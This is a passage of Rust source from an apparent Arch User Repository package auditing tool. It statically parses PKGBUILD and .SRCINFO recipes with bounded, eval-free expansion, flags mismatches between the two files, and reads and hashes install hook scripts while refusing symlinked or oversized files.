        if next_is_ident {
            out.push_str(&pat);
        } else {
            out.push_str(val);
        }
        rest = after;
    }
    out.push_str(rest);
    out
}

/// Pure-Rust bounded literal Bash brace expansion (depth 1, max 16 items, ZERO `eval` / `source`).
///
/// Examples:
/// - `obsidian-{bin,appimage}` -> `Ok(["obsidian-bin", "obsidian-appimage"])`
/// - `foo` -> `Ok(["foo"])`
/// - `foo-{a,{b,c}}` (nested) or `$(cmd)` -> `Err(reason)` so caller marks `NeedsReview`
pub fn expand_safe_braces(token: &str) -> Result<Vec<String>, String> {
    if token.contains("$(") || token.contains('`') {
        return Err(format!("Command substitution is not statically expandable: '{token}'"));
    }
    // Look for a literal `{...}` not preceded by `$`
    let bytes = token.as_bytes();
    let mut open_idx: Option<usize> = None;
    for i in 0..bytes.len() {
        if bytes[i] == b'{' && (i == 0 || bytes[i - 1] != b'$') {
            open_idx = Some(i);
            break;
        }
    }
    let Some(start) = open_idx else {
        return Ok(vec![token.to_string()]);
    };
    let rest = &token[start + 1..];
    let Some(rel_close) = rest.find('}') else {
        return Err(format!("Unclosed brace expression: '{token}'"));
    };
    let inside = &rest[..rel_close];
    let suffix = &rest[rel_close + 1..];

    // Depth-1 guard: forbid nested `{` inside group or second unescaped bare `{` in suffix
    // (allowing `${var}` parameter expansion after the brace group, e.g. `foo-{a,b}-${pkgver}`).
    let suffix_has_bare_brace = suffix.as_bytes().iter().enumerate().any(|(i, &b)| {
        b == b'{' && (i == 0 || suffix.as_bytes()[i - 1] != b'$')
    });
    if inside.contains('{') || suffix_has_bare_brace {
        return Err(format!(
            "Nested or multi-group brace expression exceeds depth-1 static limit: '{token}'"
        ));
    }
    if !inside.contains(',') {
        // Not a Bash comma brace-list (e.g. literal `{foo}` or sequence `{1..9}`)
        if inside.contains("..") {
            return Err(format!(
                "Range brace expansion is unsupported in static mode: '{token}'"
            ));
        }
        return Ok(vec![token.to_string()]);
    }
    if inside.contains('$')
        || inside.bytes().any(|b| {
            matches!(b, b';' | b'|' | b'&' | b'<' | b'>' | b'(' | b')' | b'\n' | b'\r' | b'\0')
        })
    {
        return Err(format!(
            "Unsafe or dynamic metacharacters inside brace expansion: '{token}'"
        ));
    }

    let items: Vec<&str> = inside.split(',').collect();
    if items.len() > MAX_BRACE_EXPANSION_ITEMS {
        return Err(format!(
            "Brace expansion item count ({}) exceeds safety cap ({MAX_BRACE_EXPANSION_ITEMS})",
            items.len()
        ));
    }

    let prefix = &token[..start];
    let mut expanded = Vec::with_capacity(items.len());
    for item in items {
        let candidate = format!("{prefix}{item}{suffix}");
        if candidate.len() > MAX_EXPANDED_TOKEN_LEN {
            return Err("Expanded brace token exceeds safety length cap".to_string());
        }
        expanded.push(candidate);
    }
    Ok(expanded)
}

/// Expands a PKGBUILD array (`pkgname=()`, `source=()`, etc.) using safe vars + bounded depth-1 braces.
/// Returns `(expanded_entries_with_dynamic_flag, had_any_dynamic, dynamic_reasons)`.
/// Tracking `is_dynamic` PER ENTRY ensures a single `$var` entry can NEVER suppress drift checks
/// on any static sibling entry in the same array.
fn expand_pkgbuild_array_safe(
    raw_items: &[String],
    vars: &BTreeMap<String, String>,
    validate_as_pkgnames: bool,
) -> (Vec<(String, bool)>, bool, Vec<String>) {
    let mut out = Vec::new();
    let mut had_dynamic = false;
    let mut reasons = Vec::new();

    for raw in raw_items {
        // Match Bash evaluation order: brace expansion runs BEFORE parameter expansion
        // so `{a,b}` inside a substituted variable value stays literal rather than brace-expanding.
        match expand_safe_braces(raw) {
            Ok(pieces) => {
                for piece in pieces {
                    let var_expanded = expand_safe_vars(&piece, vars);
                    if var_expanded.contains('$') || var_expanded.contains('`') {
                        had_dynamic = true;
                        reasons.push(format!("Unresolved dynamic expression '{raw}'"));
                        out.push((var_expanded, true));
                    } else if validate_as_pkgnames && validate_pkg_name(&var_expanded).is_err() {
                        had_dynamic = true;
                        reasons.push(format!(
                            "Expanded pkgname token '{var_expanded}' from '{raw}' is not a valid package identifier"
                        ));
                        out.push((var_expanded, true));
                    } else {
                        out.push((var_expanded, false));
                    }
                }
            }
            Err(reason) => {
                had_dynamic = true;
                reasons.push(reason);
                out.push((expand_safe_vars(raw, vars), true));
            }
        }
    }

    (out, had_dynamic, reasons)
}

fn detect_build_system(
    pkgname: &str,
    sources: &[SourceEntry],
    makedepends: &[String],
    pkgbuild: Option<&str>,
    has_build_fn: bool,
) -> BuildSystem {
    let lower_name = pkgname.to_ascii_lowercase();
    let lower_pb = pkgbuild.unwrap_or("").to_ascii_lowercase();

    if lower_name.ends_with("-appimage")
        || sources
            .iter()
            .any(|s| s.uri.to_ascii_lowercase().contains(".appimage"))
    {
        return BuildSystem::AppImage;
    }

    let has_compiler_makedep = makedepends.iter().any(|d| {
        let base = d
            .split(|c: char| matches!(c, '>' | '<' | '=' | ':'))
            .next()
            .unwrap_or(d)
            .trim()
            .to_ascii_lowercase();
        matches!(
            base.as_str(),
            "cargo" | "rust" | "go" | "cmake" | "meson" | "gcc" | "clang" | "python-build"
        )
    });

    let has_prebuilt_archive_source = sources.iter().any(|s| {
        let u = s.uri.to_ascii_lowercase();
        u.ends_with(".deb")
            || u.ends_with(".tar.gz")
            || u.ends_with(".tgz")
            || u.ends_with(".tar.xz")
            || u.ends_with(".txz")
            || u.ends_with(".tar.zst")
            || u.ends_with(".tzst")
    });

    if lower_name.ends_with("-bin") && !has_build_fn {
        return BuildSystem::PrebuiltBinary;
    }

    if lower_pb.contains("cargo build")
        || lower_pb.contains("cargo install")
        || makedepends.iter().any(|d| d == "cargo" || d == "rust")
    {
        return BuildSystem::Cargo;
    }
    if lower_pb.contains("go build") || makedepends.iter().any(|d| d == "go") {
        return BuildSystem::Go;
    }
    if lower_pb.contains("cmake ") || makedepends.iter().any(|d| d == "cmake") {
        return BuildSystem::CMake;
    }
    if lower_pb.contains("arch-meson")
        || lower_pb.contains("meson setup")
        || lower_pb.contains("meson compile")
        || makedepends.iter().any(|d| d == "meson")
    {
        return BuildSystem::Meson;
    }
    if lower_pb.contains("python -m build")
        || lower_pb.contains("python -m installer")
        || makedepends.iter().any(|d| d == "python-build")
    {
        return BuildSystem::PythonPep517;
    }
    if lower_pb.contains("./configure")
        || lower_pb.contains("\n  make")
        || lower_pb.contains("\tmake")
    {
        return BuildSystem::MakeAutotools;
    }
    // `-bin` packages whose `build()` merely unpacks a `.deb` / prebuilt archive (e.g. `localsend-bin`)
    // without invoking any compiler are declarative PrebuiltBinary packages!
    if lower_name.ends_with("-bin") && !has_compiler_makedep && has_prebuilt_archive_source {
        return BuildSystem::PrebuiltBinary;
    }
    if !has_build_fn && !sources.is_empty() {
        return BuildSystem::PrebuiltBinary;
    }
    if has_build_fn {
        return BuildSystem::ComplexBash;
    }
    BuildSystem::Unknown
}

/// Parses `.SRCINFO` + `PKGBUILD` into a verified `PackageIr` for the running host architecture
/// with `.SRCINFO` <-> `PKGBUILD` drift notes and separated unsupported dynamic Bash expression notes.
pub fn parse_aur_recipe(srcinfo: Option<&str>, pkgbuild: Option<&str>) -> Result<PackageIr> {
    parse_aur_recipe_for_arch(srcinfo, pkgbuild, crate::ir::HOST_ARCH)
}

/// Architecture-parameterized `.SRCINFO` + `PKGBUILD` parser (supports both `x86_64` and `aarch64`).
pub fn parse_aur_recipe_for_arch(
    srcinfo: Option<&str>,
    pkgbuild: Option<&str>,
    target_arch: &str,
) -> Result<PackageIr> {
    if srcinfo.is_none() && pkgbuild.is_none() {
        bail!("Neither .SRCINFO nor PKGBUILD provided");
    }

    let pb_view = pkgbuild.map(parse_pkgbuild_static).unwrap_or_default();
    let si = srcinfo
        .map(|s| parse_srcinfo_raw_for_arch(s, target_arch))
        .unwrap_or_default();

    // Build safe literal scalar table from PKGBUILD + .SRCINFO for bounded variable expansion
    let mut vars: BTreeMap<String, String> = BTreeMap::new();
    vars.insert("CARCH".to_string(), target_arch.to_string());
    for (k, v) in &pb_view.scalars {
        if !v.contains("$(") && !v.contains('`') && !v.contains('\n') {
            vars.insert(k.clone(), v.clone());
        }
    }
    // Expose bounded static array indices `${arr[0]}`..`${arr[31]}` (e.g. `arch[0]`, `_barch[0]` in `gojq-bin`)
    for (arr_k, items) in &pb_view.arrays {
        for (idx, item) in items.iter().take(32).enumerate() {
            if !item.contains('$') && !item.contains('`') && !item.contains('\n') && !item.contains(';') {
                vars.insert(format!("{arr_k}[{idx}]"), item.clone());
            }
        }
    }
    // Bounded 3-pass scalar chain resolution (`_pkgname="${pkgname%-bin}"`, `url=".../${_pkgname}"`)
    for _ in 0..3 {
        let snapshot = vars.clone();
        let mut changed = false;
        for (k, v) in vars.iter_mut() {
            if k.contains('[') {
                continue;
            }
            if v.contains('$') {
                let resolved = expand_safe_vars(v, &snapshot);
                if resolved != *v && !resolved.contains("$(") && !resolved.contains('`') {
                    *v = resolved;
                    changed = true;
                }
            }
        }
        if !changed {
            break;
        }
    }

    // For PKGBUILD static expansion, prefer PKGBUILD's own (already-resolved) `pkgbase` so tampered
    // `pkgbase` in PKGBUILD is never silently masked by `.SRCINFO`'s `pkgbase`, while chained
    // `pkgbase=${_base}-suite` remains resolved.
    let provisional_pkgbase = if let Some(s) = vars.get("pkgbase") {
        s.clone()
    } else if !si.pkgbase.is_empty() {
        si.pkgbase.clone()
    } else if let Some(s) = vars.get("pkgname") {
        s.clone()
    } else {
        String::new()
    };
    if !provisional_pkgbase.is_empty() {
        vars.insert("pkgbase".to_string(), provisional_pkgbase.clone());
    }

    let (expanded_pb_pkgnames_tagged, pb_pkgnames_dynamic, pb_pkgnames_dyn_reasons) = pb_view
        .arrays
        .get("pkgname")
        .map(|arr| expand_pkgbuild_array_safe(arr, &vars, true))
        .unwrap_or_else(|| (Vec::new(), false, Vec::new()));
    let expanded_pb_pkgnames: Vec<String> = expanded_pb_pkgnames_tagged
        .iter()
        .map(|(s, _)| s.clone())
        .collect();

    let pkgname = if let Some(first) = si.pkgnames.first() {
        first.clone()
    } else if !si.pkgbase.is_empty() {
        si.pkgbase.clone()
    } else if let Some(s) = pb_view.scalars.get("pkgname") {
        expand_safe_vars(s, &vars)
    } else if let Some(first) = expanded_pb_pkgnames.first() {
        first.clone()
    } else {
        bail!("Unable to determine pkgname from .SRCINFO or PKGBUILD");
    };
    validate_pkg_name(&pkgname).map_err(|e| anyhow::anyhow!(e))?;

    let pkgbase = if !si.pkgbase.is_empty() {
        si.pkgbase.clone()
    } else if let Some(s) = pb_view.scalars.get("pkgbase") {
        expand_safe_vars(s, &vars)
    } else {
        pkgname.clone()
    };
    validate_pkg_name(&pkgbase).map_err(|e| anyhow::anyhow!(e))?;

    let split_packages = if !si.pkgnames.is_empty() {
        si.pkgnames.clone()
    } else if !expanded_pb_pkgnames.is_empty() {
        expanded_pb_pkgnames.clone()
    } else {
        vec![pkgname.clone()]
    };

    let pkgver = if !si.pkgver.is_empty() {
        si.pkgver.clone()
    } else {
        pb_view.scalars.get("pkgver").cloned().unwrap_or_default()
    };
    let pkgrel = if !si.pkgrel.is_empty() {
        si.pkgrel.clone()
    } else {
        pb_view
            .scalars
            .get("pkgrel")
            .cloned()
            .unwrap_or_else(|| "1".to_string())
    };
    let epoch = si.epoch.clone().or_else(|| pb_view.scalars.get("epoch").cloned());

    if !pb_view.scalars.contains_key("pkgbase") {
        vars.insert("pkgbase".to_string(), pkgbase.clone());
    }
    vars.insert("pkgname".to_string(), pkgname.clone());
    vars.insert("pkgver".to_string(), pkgver.clone());
    vars.insert("pkgrel".to_string(), pkgrel.clone());
    // Re-run bounded scalar chain resolution now that pkgname/pkgver/pkgrel are finalized
    for _ in 0..3 {
        let snapshot = vars.clone();
        let mut changed = false;
        for (k, v) in vars.iter_mut() {
            if k.contains('[') {
                continue;
            }
            if v.contains('$') {
                let resolved = expand_safe_vars(v, &snapshot);
                if resolved != *v && !resolved.contains("$(") && !resolved.contains('`') {
                    *v = resolved;
                    changed = true;
                }
            }
        }
        if !changed {
            break;
        }
    }

    let pkgdesc = if !si.pkgdesc.is_empty() {
        si.pkgdesc.clone()
    } else {
        pb_view.scalars.get("pkgdesc").cloned().unwrap_or_default()
    };
    let url = if !si.url.is_empty() {
        si.url.clone()
    } else {
        pb_view.scalars.get("url").cloned().unwrap_or_default()
    };
    let license = if !si.license.is_empty() {
        si.license.clone()
    } else {
        pb_view.arrays.get("license").cloned().unwrap_or_default()
    };
    let arch = if !si.arch.is_empty() {
        si.arch.clone()
    } else {
        pb_view.arrays.get("arch").cloned().unwrap_or_default()
    };
    let merge_pb_arch_array = |base_key: &str| -> Vec<String> {
        let mut out = Vec::new();
        if let Some(common) = pb_view.arrays.get(base_key) {
            for item in common {
                push_unique(&mut out, item);
            }
        }
        let arch_key = format!("{base_key}_{target_arch}");
        if let Some(arch_items) = pb_view.arrays.get(&arch_key) {
            for item in arch_items {
                push_unique(&mut out, item);
            }
        }
        out
    };
    let depends = if !si.depends.is_empty() {
        si.depends.clone()
    } else {
        merge_pb_arch_array("depends")
    };
    let makedepends = if !si.makedepends.is_empty() {
        si.makedepends.clone()
    } else {
        merge_pb_arch_array("makedepends")
    };
    let checkdepends = if !si.checkdepends.is_empty() {
        si.checkdepends.clone()
    } else {
        merge_pb_arch_array("checkdepends")
    };
    let optdepends = if !si.optdepends.is_empty() {
        si.optdepends.clone()
    } else {
        merge_pb_arch_array("optdepends")
    };
    let provides = if !si.provides.is_empty() {
        si.provides.clone()
    } else {
        merge_pb_arch_array("provides")
    };
    let conflicts = if !si.conflicts.is_empty() {
        si.conflicts.clone()
    } else {
        merge_pb_arch_array("conflicts")
    };
    let replaces = if !si.replaces.is_empty() {
        si.replaces.clone()
    } else {
        merge_pb_arch_array("replaces")
    };
    let backup = if !si.backup.is_empty() {
        si.backup.clone()
    } else {
        pb_view.arrays.get("backup").cloned().unwrap_or_default()
    };
    let validpgpkeys = if !si.validpgpkeys.is_empty() {
        si.validpgpkeys.clone()
    } else {
        pb_view.arrays.get("validpgpkeys").cloned().unwrap_or_default()
    };
    let mut install_scripts = Vec::new();
    let mut dynamic_notes = Vec::new();
    for s in &si.install_scripts {
        push_unique(&mut install_scripts, s);
    }
    if let Some(top_inst) = pb_view.scalars.get("install") {
        let exp = expand_safe_vars(top_inst, &vars);
        if !exp.is_empty() {
            if exp.contains('$') || exp.contains('`') {
                if srcinfo.is_none() {
                    dynamic_notes.push(format!("Dynamic install script expression in PKGBUILD: '{top_inst}'"));
                }
            } else {
                push_unique(&mut install_scripts, &exp);
            }
        }
    }
    for fn_inst in &pb_view.package_fn_installs {
        let exp = expand_safe_vars(fn_inst, &vars);
        if !exp.is_empty() {
            if exp.contains('$') || exp.contains('`') {
                if srcinfo.is_none() {
                    dynamic_notes.push(format!("Dynamic package() install script expression in PKGBUILD: '{fn_inst}'"));
                }
            } else {
                push_unique(&mut install_scripts, &exp);
            }
        }
    }
    let install_script = install_scripts
        .first()
        .filter(|s| !s.is_empty())
        .cloned()
        .or_else(|| si.install_script.as_ref().filter(|s| !s.is_empty()).cloned())
        .or_else(|| {
            pb_view
                .scalars
                .get("install")
                .filter(|s| !s.is_empty())
                .cloned()
        })
        .or_else(|| {
            pb_view
                .package_fn_installs
                .first()
                .filter(|s| !s.is_empty())
                .cloned()
        });

    // Assemble sources (common + target_arch) with matched checksums
    let source_arch_key = format!("source_{target_arch}");
    let mut sources = Vec::new();
    if srcinfo.is_some() {
        for (idx, raw) in si.sources_common.iter().enumerate() {
            let (filename, uri) = split_source_uri(raw);
            let (checksum_kind, checksum) = resolve_checksum_for_idx(&si.sums_common, idx);
            sources.push(SourceEntry {
                filename,
                uri,
                arch: None,
                checksum_kind,
                checksum,
            });
        }
        for (idx, raw) in si.sources_arch.iter().enumerate() {
            let (filename, uri) = split_source_uri(raw);
            let (checksum_kind, checksum) = resolve_checksum_for_idx(&si.sums_arch, idx);
            sources.push(SourceEntry {
                filename,
                uri,
                arch: Some(target_arch.to_string()),
                checksum_kind,
                checksum,
            });
        }
    } else {
        let mut pb_sums_common = BTreeMap::new();
        let mut pb_sums_arch = BTreeMap::new();
        for k in ["sha512sums", "b2sums", "sha256sums", "sha1sums", "md5sums"] {
            if let Some(v) = pb_view.arrays.get(k) {
                pb_sums_common.insert(k.to_string(), v.clone());
            }
            if let Some(v) = pb_view.arrays.get(&format!("{k}_{target_arch}")) {
                pb_sums_arch.insert(k.to_string(), v.clone());
            }
        }
        if let Some(arr) = pb_view.arrays.get("source") {
            let (expanded, _, dyn_r) = expand_pkgbuild_array_safe(arr, &vars, false);
            dynamic_notes.extend(dyn_r);
            for (idx, (raw, _)) in expanded.iter().enumerate() {
                let (filename, uri) = split_source_uri(raw);
                let (checksum_kind, checksum) = resolve_checksum_for_idx(&pb_sums_common, idx);
                sources.push(SourceEntry {
                    filename,
                    uri,
                    arch: None,
                    checksum_kind,
                    checksum,
                });
            }
        }
        if let Some(arr) = pb_view.arrays.get(&source_arch_key) {
            let (expanded, _, dyn_r) = expand_pkgbuild_array_safe(arr, &vars, false);
            dynamic_notes.extend(dyn_r);
            for (idx, (raw, _)) in expanded.iter().enumerate() {
                let (filename, uri) = split_source_uri(raw);
                let (checksum_kind, checksum) = resolve_checksum_for_idx(&pb_sums_arch, idx);
                sources.push(SourceEntry {
                    filename,
                    uri,
                    arch: Some(target_arch.to_string()),
                    checksum_kind,
                    checksum,
                });
            }
        }
    }

    // Drift detection between .SRCINFO and PKGBUILD
    // Confirmed static mismatches -> `drift_notes` (Critical / Rejected)
    // Unsupported dynamic expressions -> `dynamic_notes` (High / NeedsReview)
    let mut drift_notes = Vec::new();
    if srcinfo.is_some() && pkgbuild.is_some() {
        if let Some(pb_base) = pb_view.scalars.get("pkgbase") {
            let exp_base = expand_safe_vars(pb_base, &vars);
            if exp_base.contains('$') || exp_base.contains('`') {
                dynamic_notes.push(format!("Dynamic pkgbase expression in PKGBUILD: '{pb_base}'"));
            } else if !si.pkgbase.is_empty() && exp_base != si.pkgbase {
                drift_notes.push(format!(
                    "pkgbase mismatch: .SRCINFO='{}' vs PKGBUILD='{}'",
                    si.pkgbase, exp_base
                ));
            }
        }
        if let Some(pb_ver) = pb_view.scalars.get("pkgver") {
            let exp_ver = expand_safe_vars(pb_ver, &vars);
            if exp_ver.contains('$') || exp_ver.contains('`') {
                dynamic_notes.push(format!("Dynamic pkgver expression in PKGBUILD: '{pb_ver}'"));
            } else if !si.pkgver.is_empty() && !exp_ver.is_empty() && exp_ver != si.pkgver {
                drift_notes.push(format!(
                    "pkgver mismatch: .SRCINFO='{}' vs PKGBUILD='{}'",
                    si.pkgver, exp_ver
                ));
            }
        }
        if let Some(pb_rel) = pb_view.scalars.get("pkgrel") {
            let exp_rel = expand_safe_vars(pb_rel, &vars);
            if exp_rel.contains('$') || exp_rel.contains('`') {
                dynamic_notes.push(format!("Dynamic pkgrel expression in PKGBUILD: '{pb_rel}'"));
            } else if !si.pkgrel.is_empty() && !exp_rel.is_empty() && exp_rel != si.pkgrel {
                drift_notes.push(format!(
                    "pkgrel mismatch: .SRCINFO='{}' vs PKGBUILD='{}'",
                    si.pkgrel, exp_rel
                ));
            }
        }
        if let Some(pb_ep) = pb_view.scalars.get("epoch") {
            let exp_ep = expand_safe_vars(pb_ep, &vars);
            if exp_ep.contains('$') || exp_ep.contains('`') {
                dynamic_notes.push(format!("Dynamic epoch expression in PKGBUILD: '{pb_ep}'"));
            } else if si.epoch.as_deref() != Some(exp_ep.as_str()) && !exp_ep.is_empty() {
                drift_notes.push(format!(
                    "epoch mismatch: .SRCINFO={:?} vs PKGBUILD='{}'",
                    si.epoch, exp_ep
                ));
            }
        }
        if let Some(pb_name) = pb_view.scalars.get("pkgname") {
            let exp_name = expand_safe_vars(pb_name, &vars);
            if exp_name.contains('$') || exp_name.contains('`') {
                dynamic_notes.push(format!("Dynamic pkgname expression in PKGBUILD: '{pb_name}'"));
            } else if !si.pkgnames.is_empty() && !si.pkgnames.iter().any(|n| n == &exp_name) {
                drift_notes.push(format!(
                    "pkgname mismatch: .SRCINFO={:?} vs PKGBUILD='{}'",
                    si.pkgnames, exp_name
                ));
            }
        }
        if pb_view.arrays.contains_key("pkgname") {
            if pb_pkgnames_dynamic {
                dynamic_notes.extend(pb_pkgnames_dyn_reasons);
                // NEVER let a sibling `$var` or dynamic brace suppress drift checks on static pkgnames!
                if !si.pkgnames.is_empty() {
                    for (pb_n, is_dyn) in &expanded_pb_pkgnames_tagged {
                        if !is_dyn && !si.pkgnames.iter().any(|x| x == pb_n) {
                            drift_notes.push(format!(
                                "split pkgname() static entry '{pb_n}' in PKGBUILD is absent from .SRCINFO ({:?})",
                                si.pkgnames
                            ));
                        }
                    }
                    if expanded_pb_pkgnames_tagged.len() > si.pkgnames.len() {
                        drift_notes.push(format!(
                            "split pkgname() count exceeds .SRCINFO ({} > {})",
                            expanded_pb_pkgnames_tagged.len(),
                            si.pkgnames.len()
                        ));
                    }
                }
            } else if !si.pkgnames.is_empty() && expanded_pb_pkgnames != si.pkgnames {
                drift_notes.push(format!(
                    "split pkgname() array mismatch: .SRCINFO={:?} vs PKGBUILD={:?}",
                    si.pkgnames, expanded_pb_pkgnames
                ));
            }
        }
        for (arr_key, si_list) in [
            ("source", &si.sources_common),
            (source_arch_key.as_str(), &si.sources_arch),
        ] {
            if let Some(pb_src) = pb_view.arrays.get(arr_key) {
                let (exp_src, had_dyn, dyn_r) = expand_pkgbuild_array_safe(pb_src, &vars, false);
                if had_dyn {
                    dynamic_notes.extend(dyn_r);
                    // NEVER allow a dynamic sibling item (`"$foo"`) to mask a tampered static source entry!
                    if exp_src.len() > si_list.len() {
                        drift_notes.push(format!(
                            "{arr_key}() count exceeds .SRCINFO ({} > {})",
                            exp_src.len(),
                            si_list.len()
                        ));
                    }
                    for (idx, (pb_s, is_dyn)) in exp_src.iter().enumerate() {
                        if !is_dyn {
                            let matched_at_idx = si_list.get(idx).is_some_and(|s| s == pb_s);
                            let present_anywhere = si_list.iter().any(|s| s == pb_s);
                            if !matched_at_idx && !present_anywhere {
                                drift_notes.push(format!(
                                    "{arr_key}() static entry drift: PKGBUILD='{}' is absent from .SRCINFO",
                                    pb_s
                                ));
                            }
                        }
                    }
                } else if exp_src.len() != si_list.len() {
                    drift_notes.push(format!(
                        "{arr_key}() count mismatch: .SRCINFO={} vs PKGBUILD={}",
                        si_list.len(),
                        exp_src.len()
                    ));
                } else {
                    for (si_s, (pb_s, _)) in si_list.iter().zip(exp_src.iter()) {
                        if !pb_s.contains('$') && pb_s != si_s {
                            drift_notes.push(format!(
                                "{arr_key}() entry drift: .SRCINFO='{}' vs PKGBUILD='{}'",
                                si_s, pb_s
                            ));
                        }
                    }
                }
            }
        }
        // Checksum arrays drift check (common & _x86_64) — NEVER bypassed by dynamic_notes
        for sum_key in ["sha256sums", "sha512sums", "b2sums", "sha1sums", "md5sums"] {
            if let Some(pb_sums) = pb_view.arrays.get(sum_key) {
                let si_sums = si.sums_common.get(sum_key).cloned().unwrap_or_default();
                let pb_norm: Vec<String> =
                    pb_sums.iter().map(|s| s.trim().to_ascii_lowercase()).collect();
                let si_norm: Vec<String> =
                    si_sums.iter().map(|s| s.trim().to_ascii_lowercase()).collect();
                if pb_norm != si_norm {
                    drift_notes.push(format!(
                        "{sum_key}() mismatch: .SRCINFO={si_norm:?} vs PKGBUILD={pb_norm:?}"
                    ));
                }
            }
            let sum_key_arch = format!("{sum_key}_{target_arch}");
            if let Some(pb_sums) = pb_view.arrays.get(&sum_key_arch) {
                let si_sums = si.sums_arch.get(sum_key).cloned().unwrap_or_default();
                let pb_norm: Vec<String> =
                    pb_sums.iter().map(|s| s.trim().to_ascii_lowercase()).collect();
                let si_norm: Vec<String> =
                    si_sums.iter().map(|s| s.trim().to_ascii_lowercase()).collect();
                if pb_norm != si_norm {
                    drift_notes.push(format!(
                        "{sum_key_arch}() mismatch: .SRCINFO={si_norm:?} vs PKGBUILD={pb_norm:?}"
                    ));
                }
            }
        }
        // Runtime/build dependency arrays drift check (common & _{target_arch})
        let dep_arch_key = format!("depends_{target_arch}");
        let makedep_arch_key = format!("makedepends_{target_arch}");
        for (pb_key, si_list) in [
            ("depends", &si.depends),
            (dep_arch_key.as_str(), &si.depends),
            ("makedepends", &si.makedepends),
            (makedep_arch_key.as_str(), &si.makedepends),
        ] {
            if let Some(pb_deps) = pb_view.arrays.get(pb_key) {
                let (exp_deps, had_dyn, dyn_r) = expand_pkgbuild_array_safe(pb_deps, &vars, false);
                if had_dyn {
                    dynamic_notes.extend(dyn_r);
                }
                for (d, is_dyn) in exp_deps {
                    if !is_dyn && !d.contains('$') && !d.contains('{') && !si_list.iter().any(|x| x == &d) {
                        drift_notes.push(format!(
                            "{pb_key}() entry '{d}' in PKGBUILD is absent from .SRCINFO"
                        ));
                    }
                }
            }
        }
        // Strict bidirectional `install=` lifecycle hook parity check across top-level and `package*()` functions
        // (catches benign.install vs evil.install, hidden split-package hooks, and dynamic `$var` hooks)
        let mut pb_install_set: Vec<String> = Vec::new();
        let mut pb_install_dynamic = false;
        if let Some(raw_top) = pb_view.scalars.get("install") {
            let exp_inst = expand_safe_vars(raw_top, &vars);
            if !exp_inst.is_empty() {
                if exp_inst.contains('$') || exp_inst.contains('`') {
                    pb_install_dynamic = true;
                    drift_notes.push(format!(
                        "PKGBUILD declares unverified dynamic install='{exp_inst}' (cannot guarantee parity with .SRCINFO={:?})",
                        si.install_scripts
                    ));
                } else {
                    push_unique(&mut pb_install_set, &exp_inst);
                }
            }
        }
        for raw_fn_inst in &pb_view.package_fn_installs {
            let exp_inst = expand_safe_vars(raw_fn_inst, &vars);
            if !exp_inst.is_empty() {
                if exp_inst.contains('$') || exp_inst.contains('`') {
                    pb_install_dynamic = true;
                    drift_notes.push(format!(
                        "PKGBUILD package() declares unverified dynamic install='{exp_inst}' (cannot guarantee parity with .SRCINFO={:?})",
                        si.install_scripts
                    ));
                } else {
                    push_unique(&mut pb_install_set, &exp_inst);
                }
            }
        }
        if !pb_install_dynamic {
            pb_install_set.sort();
            let mut si_install_set = si.install_scripts.clone();
            si_install_set.sort();
            if pb_install_set != si_install_set {
                drift_notes.push(format!(
                    "install script mismatch: .SRCINFO={:?} vs PKGBUILD={:?}",
                    si_install_set, pb_install_set
                ));
            }
        }
    }

    let build_system = detect_build_system(
        &pkgname,
        &sources,
        &makedepends,
        pkgbuild,
        pb_view.has_build_fn,
    );

    Ok(PackageIr {
        pkgbase,
        pkgname,
        split_packages,
        pkgver,
        pkgrel,
        epoch,
        pkgdesc,
        url,
        license,
        arch,
        depends,
        makedepends,
        checkdepends,
        optdepends,
        provides,
        conflicts,
        replaces,
        backup,
        sources,
        validpgpkeys,
        install_script,
        install_scripts,
        build_system,
        has_prepare_fn: pb_view.has_prepare_fn,
        has_build_fn: pb_view.has_build_fn,
        has_check_fn: pb_view.has_check_fn,
        has_package_fn: pb_view.has_package_fn,
        srcinfo_present: srcinfo.is_some(),
        pkgbuild_present: pkgbuild.is_some(),
        pkgbuild_sha256: pkgbuild.map(|s| sha256_bytes(s.as_bytes())).unwrap_or_default(),
        srcinfo_sha256: srcinfo.map(|s| sha256_bytes(s.as_bytes())).unwrap_or_default(),
        install_hooks_sha256: String::new(),
        aur_git_commit: None,
        drift_notes,
        dynamic_notes,
    })
}

/// Safely opens and reads raw bytes of an optional recipe file with `O_NOFOLLOW | O_CLOEXEC | O_NONBLOCK`,
/// regular-file verification, and a strict byte cap (returns `Ok(None)` ONLY on `NotFound`).
fn read_optional_recipe_bytes_bounded(
    path: &Path,
    label: &str,
    max_bytes: usize,
) -> Result<Option<Vec<u8>>> {
    let file = match OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK)
        .open(path)
    {
        Ok(f) => f,
        Err(e) if e.kind() == ErrorKind::NotFound => return Ok(None),
        Err(e) => {
            bail!(
                "Refusing symlink or unreadable {label} in recipe ({}): {e}",
                path.display()
            );
        }
    };
    let meta = file.metadata()?;
    if !meta.file_type().is_file() {
        bail!("Refusing non-regular {label} in recipe: {}", path.display());
    }
    let mut buf = Vec::new();
    file.take((max_bytes as u64).saturating_add(1))
        .read_to_end(&mut buf)?;
    if buf.len() > max_bytes {
        bail!("{label} exceeds {max_bytes}-byte safety cap: {}", path.display());
    }
    Ok(Some(buf))
}

/// Reads and deterministically hashes exact raw disk bytes of every declared `.install` hook script
/// in `dir` using `O_NOFOLLOW | O_CLOEXEC | O_NONBLOCK` + bounded raw-byte cap.
/// Returns `(combined_install_body_for_audit, install_hooks_sha256)`.
pub fn read_and_hash_recipe_install_hooks(
    dir: &Path,
    ir: &PackageIr,
) -> Result<(Option<String>, String)> {
    const MAX_INSTALL_SCRIPTS_TOTAL_BYTES: usize = 256 * 1024;
    let mut script_names: Vec<String> = ir.install_scripts.clone();
    if let Some(ref single) = ir.install_script {
        push_unique(&mut script_names, single);
    }
    script_names.sort();
    if script_names.is_empty() {
        return Ok((None, String::new()));
    }
    let mut combined_install = String::new();
    let mut hash_rows: Vec<String> = Vec::with_capacity(script_names.len());
    let mut raw_bytes_read: usize = 0;
    for rel in &script_names {
        if rel.is_empty()
            || rel.starts_with('.')
            || rel.contains('/')
            || rel.contains('\\')
            || rel.contains("..")
            || rel.contains('\0')
        {
            bail!("Unsafe .install script filename declared in recipe: '{rel}'");
        }
        let remaining = MAX_INSTALL_SCRIPTS_TOTAL_BYTES.saturating_sub(raw_bytes_read);
        let Some(raw) =
            read_optional_recipe_bytes_bounded(&dir.join(rel), ".install script", remaining)?
        else {
            hash_rows.push(format!("missing|{rel}"));
            continue;
        };
        raw_bytes_read = raw_bytes_read.saturating_add(raw.len());
        hash_rows.push(format!("file|{rel}|{}", sha256_bytes(&raw)));
